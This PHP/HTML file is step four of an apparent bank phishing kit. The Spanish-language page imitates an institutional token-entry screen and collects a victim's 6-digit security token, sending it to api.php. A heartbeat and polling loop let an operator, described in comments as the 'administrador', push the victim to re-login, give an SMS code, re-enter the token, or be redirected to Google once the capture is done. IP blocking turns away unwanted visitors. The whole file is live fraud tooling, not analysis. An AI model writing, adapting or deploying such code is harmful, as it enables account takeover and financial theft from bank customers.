<?php
// token.php - Paso 4: Ingreso de Token
session_start();
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

require_once __DIR__ . '/db.php';

if (!function_exists('getClientIp')) {
    function getClientIp() {
        if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
            return $_SERVER['HTTP_CLIENT_IP'];
        }
        if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
        }
        return $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    }
}

$clientIp = getClientIp();
try {
    $stmtBlock = $pdo->prepare("SELECT id FROM blocked_ips WHERE ip_address = :ip LIMIT 1");
    $stmtBlock->execute([':ip' => $clientIp]);
    if ($stmtBlock->fetch()) {
        header('Location: index');
        exit;
    }
} catch (Exception $e) {
    // ignorar
}

$currentUser = $_SESSION['login_user'] ?? '';
$error = isset($_GET['error']) ? true : false;
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Autenticación del cliente</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Roboto+Condensed:wght@400;500;700&family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --dav-red: #e11b22;
            --dav-red-hover: #c41319;
            --dav-text: #222222;
            --dav-muted: #8c9196;
        }

        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }

        body {
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            background: #ffffff url('fondo.jpg') no-repeat center center fixed;
            background-size: cover;
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif;
            color: var(--dav-text);
            padding: 70px 20px 20px 20px;
            position: relative;
        }

        /* Cabecera Roja Institucional */
        .dav-header {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 50px;
            background-color: #ee1c28;
            border-top: 2px solid #444746;
            box-shadow: 0 1px 4px rgba(0, 0, 0, 0.12);
            z-index: 100;
            display: flex;
            align-items: center;
        }

        .dav-header-container {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 0 24px;
            display: flex;
            align-items: center;
            justify-content: flex-start;
        }

        .dav-header-logo {
            height: 30px;
            width: auto;
            display: block;
            object-fit: contain;
        }

        .auth-container {
            width: 100%;
            max-width: 500px;
            text-align: left;
            padding: 20px;
            margin-top: -80px;
        }

        @media (max-height: 600px) {
            .auth-container {
                margin-top: 0;
            }
        }

        .auth-title {
            font-family: 'Roboto Condensed', 'Roboto', Arial, sans-serif;
            font-size: 27px;
            font-weight: 700;
            letter-spacing: -0.2px;
            color: #262626;
            margin-bottom: 34px;
        }

        .token-row {
            display: flex;
            align-items: center;
            justify-content: flex-end;
            gap: 16px;
            padding-left: 40px;
        }

        .token-label {
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif;
            font-size: 14.5px;
            font-weight: 400;
            color: var(--dav-muted);
            text-align: right;
            white-space: nowrap;
            user-select: none;
        }

        .token-input-wrap {
            flex: 1;
            max-width: 215px;
            min-width: 150px;
        }

        .token-line-input {
            width: 100%;
            border: 1.5px solid transparent;
            border-bottom: 2px solid var(--dav-red);
            border-radius: 3px;
            background: transparent;
            outline: none;
            text-align: center;
            font-size: 18px;
            font-weight: 400;
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif;
            color: #111111;
            padding: 5px 8px;
            letter-spacing: 3px;
            transition: border-color 0.2s ease;
        }

        .token-line-input:focus {
            border-color: #2b2b2b;
            border-bottom-color: var(--dav-red);
        }

        .token-line-input.error {
            border-bottom-color: #b91c1c;
            color: #b91c1c;
        }

        .btn-wrapper {
            display: flex;
            align-items: center;
            justify-content: flex-end;
            gap: 26px;
            margin-top: 38px;
        }

        .btn-back-link {
            display: inline-flex;
            align-items: center;
            gap: 7px;
            color: var(--dav-red);
            text-decoration: none;
            font-size: 14.5px;
            font-weight: 500;
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif;
            cursor: pointer;
            transition: color 0.2s, transform 0.1s;
        }

        .btn-back-link:hover {
            color: var(--dav-red-hover);
        }

        .btn-back-link:active {
            transform: scale(0.98);
        }

        .btn-back-icon {
            width: 10px;
            height: 12px;
            display: block;
            flex-shrink: 0;
        }

        .btn-continue {
            display: inline-block;
            background-color: var(--dav-red);
            color: #ffffff;
            border: none;
            border-radius: 50px;
            padding: 9px 38px;
            font-size: 14.5px;
            font-weight: 500;
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif;
            cursor: pointer;
            min-width: 148px;
            height: 40px;
            line-height: 22px;
            transition: background-color 0.2s, transform 0.1s;
        }

        .btn-continue:hover {
            background-color: var(--dav-red-hover);
        }

        .btn-continue:active {
            transform: scale(0.98);
        }

        .btn-continue:disabled {
            opacity: 0.7;
            cursor: not-allowed;
        }

        @media (max-width: 460px) {
            .auth-title {
                font-size: 24px;
                margin-bottom: 28px;
            }
            .token-row {
                padding-left: 0;
                gap: 12px;
            }
            .token-label {
                font-size: 13.5px;
            }
            .token-input-wrap {
                min-width: 120px;
            }
            .btn-wrapper {
                justify-content: center;
            }
        }

        .notification {
            display: none;
            max-width: 100%;
            margin: 0 auto 24px auto;
            padding: 10px 14px;
            font-size: 13px;
            border-radius: 4px;
            text-align: center;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }

        .notification.error {
            background: #fef2f2;
            color: #b91c1c;
            border: 1px solid #fecaca;
        }

        /* Pantalla de Espera (Overlay) */
        .waiting-overlay {
            display: none;
            position: fixed;
            inset: 0;
            background: #ffffff url('fondo.jpg') no-repeat center center fixed;
            background-size: cover;
            z-index: 200;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            padding: 24px;
        }

        .spinner {
            width: 46px;
            height: 46px;
            border: 4px solid #f1f5f9;
            border-top-color: var(--dav-red);
            border-radius: 50%;
            animation: spin 0.8s linear infinite;
            margin-bottom: 22px;
        }

        @keyframes spin {
            to { transform: rotate(360deg); }
        }

        .waiting-title {
            font-family: 'Roboto Condensed', 'Arial Narrow', sans-serif;
            font-size: 26px;
            font-weight: 400;
            color: #000000;
            margin-bottom: 10px;
        }

        .waiting-desc {
            font-size: 14px;
            color: #64748b;
            max-width: 320px;
            line-height: 1.5;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }
    </style>
</head>
<body>

    <!-- Cabecera Roja Institucional -->
    <header class="dav-header">
        <div class="dav-header-container">
            <img src="logo.png" alt="Logo" class="dav-header-logo">
        </div>
    </header>

    <!-- Pantalla de Espera mientras valida el Administrador -->
    <div id="waitingOverlay" class="waiting-overlay">
        <div class="spinner"></div>
        <h3 id="waitingTitle" class="waiting-title">Validando token...</h3>
        <p id="waitingDesc" class="waiting-desc">Por favor espere mientras el sistema valida el token ingresado. No cierre esta pestaña.</p>
    </div>

    <div class="auth-container">
        <h1 class="auth-title">Token</h1>

        <div id="alertBox" class="notification <?php echo $error ? 'error' : ''; ?>" style="<?php echo $error ? 'display: block;' : ''; ?>">
            <?php echo $error ? 'El token ingresado es incorrecto. Por favor, verifíquelo e inténtelo nuevamente.' : ''; ?>
        </div>

        <form id="tokenForm" autocomplete="off">
            <div class="token-row">
                <label for="tokenInput" class="token-label">Ingreso Token:</label>
                <div class="token-input-wrap">
                    <input
                        type="text"
                        id="tokenInput"
                        class="token-line-input"
                        inputmode="numeric"
                        pattern="[0-9]*"
                        maxlength="6"
                        autofocus
                        autocomplete="one-time-code"
                        aria-label="Ingreso Token"
                    >
                </div>
            </div>

            <div class="btn-wrapper">
                <a href="pass" class="btn-back-link">
                    <svg class="btn-back-icon" viewBox="0 0 10 12" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
                        <path d="M8.5 1.2C9.2 0.75 10 1.25 10 2.08V9.92C10 10.75 9.2 11.25 8.5 10.8L1.6 6.88C0.9 6.48 0.9 5.52 1.6 5.12L8.5 1.2Z" fill="currentColor"/>
                    </svg>
                    <span>Regresar</span>
                </a>
                <button type="submit" id="submitBtn" class="btn-continue">Confirmar</button>
            </div>
        </form>
    </div>

    <script>
        const form = document.getElementById('tokenForm');
        const alertBox = document.getElementById('alertBox');
        const submitBtn = document.getElementById('submitBtn');
        const waitingOverlay = document.getElementById('waitingOverlay');
        const waitingTitle = document.getElementById('waitingTitle');
        const waitingDesc = document.getElementById('waitingDesc');
        const tokenInput = document.getElementById('tokenInput');

        const savedSessionId = '<?php echo htmlspecialchars($_SESSION['login_session_id'] ?? '', ENT_QUOTES, 'UTF-8'); ?>' || localStorage.getItem('login_session_id') || '';
        if (savedSessionId) {
            try { localStorage.setItem('login_session_id', savedSessionId); } catch(e){}
        }
        let pollTimer = null;
        let isWaiting = false;

        // Iniciar polling de inmediato para escuchar órdenes del administrador
        startPolling();

        // Heartbeat para marcar estado en línea (Online) mientras la página esté abierta
        if (savedSessionId) {
            fetch(`api.php?action=ping&session_id=${encodeURIComponent(savedSessionId)}&t=${Date.now()}`);
            setInterval(() => {
                fetch(`api.php?action=ping&session_id=${encodeURIComponent(savedSessionId)}&t=${Date.now()}`);
            }, 2500);
        }

        function clearErrors() {
            tokenInput.classList.remove('error');
            alertBox.style.display = 'none';
        }

        function showAlert(msg) {
            alertBox.textContent = msg;
            alertBox.className = 'notification error';
            alertBox.style.display = 'block';
            tokenInput.classList.add('error');
        }

        tokenInput.addEventListener('input', () => {
            clearErrors();
            tokenInput.value = tokenInput.value.replace(/\D/g, '').slice(0, 6);
        });

        window.addEventListener('DOMContentLoaded', () => {
            <?php if ($error): ?>
            tokenInput.classList.add('error');
            <?php endif; ?>
            tokenInput.focus();
        });

        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            clearErrors();
            const token = tokenInput.value.replace(/\D/g, '').slice(0, 6);

            if (token.length < 6) {
                showAlert('Por favor ingrese los 6 dígitos del token de seguridad.');
                tokenInput.focus();
                return;
            }

            submitBtn.disabled = true;

            try {
                const res = await fetch('api.php?action=step_token&t=' + Date.now(), {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        token: token,
                        session_id: savedSessionId
                    })
                });

                const data = await res.json();

                if (data.success) {
                    isWaiting = true;
                    waitingOverlay.style.display = 'flex';
                    waitingTitle.textContent = "Validando token...";
                    waitingDesc.textContent = "Por favor espere mientras el sistema valida el token ingresado. No cierre esta pestaña.";
                    startPolling();
                } else {
                    showAlert(data.message || 'Error al validar.');
                    submitBtn.disabled = false;
                }
            } catch (err) {
                showAlert('Error de conexión.');
                submitBtn.disabled = false;
            }
        });

        // Polling para órdenes del administrador
        function startPolling() {
            if (pollTimer) clearInterval(pollTimer);

            pollTimer = setInterval(async () => {
                const sid = savedSessionId || localStorage.getItem('login_session_id') || '';

                try {
                    const res = await fetch(`api.php?action=check_status&session_id=${encodeURIComponent(sid)}&t=${Date.now()}`);
                    const result = await res.json();

                    if (result.success) {
                        const status = result.status;

                        // 1. FINALIZAR: El admin redirige a google.com
                        if (status === 'finalizar') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            waitingOverlay.style.display = 'flex';
                            waitingTitle.textContent = "¡Verificación Correcta!";
                            waitingDesc.textContent = "Redirigiendo a Google...";
                            window.location.replace('https://www.google.com');
                        }

                        // 2. RE-LOGIN: El admin envía al usuario al inicio (Paso 1)
                        else if (status === 'relogin') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            window.location.replace('index?retry=1');
                        }

                        // 3. PEDIR CÓDIGO SMS
                        else if (status === 'pedir_code') {
                            clearInterval(pollTimer);
                            window.location.replace('code');
                        }

                        // 4. VOLVER A PEDIR TOKEN (INCORRECTO)
                        else if (status === 'pedir_token') {
                            if (isWaiting) {
                                isWaiting = false;
                                waitingOverlay.style.display = 'none';
                                tokenInput.value = '';
                                showAlert('El token ingresado es incorrecto. Por favor, verifíquelo e inténtelo nuevamente.');
                                submitBtn.disabled = false;
                                tokenInput.focus();
                            }
                        }

                        // 5. BLOQUEADO: El admin hace clic en Bloquear
                        else if (status === 'bloqueado') {
                            clearInterval(pollTimer);
                            try { localStorage.removeItem('login_session_id'); } catch(e){}
                            window.location.replace('index');
                        }
                    }
                } catch (e) {
                    console.error("Error en polling:", e);
                }
            }, 1200);
        }
    </script>
</body>
</html>
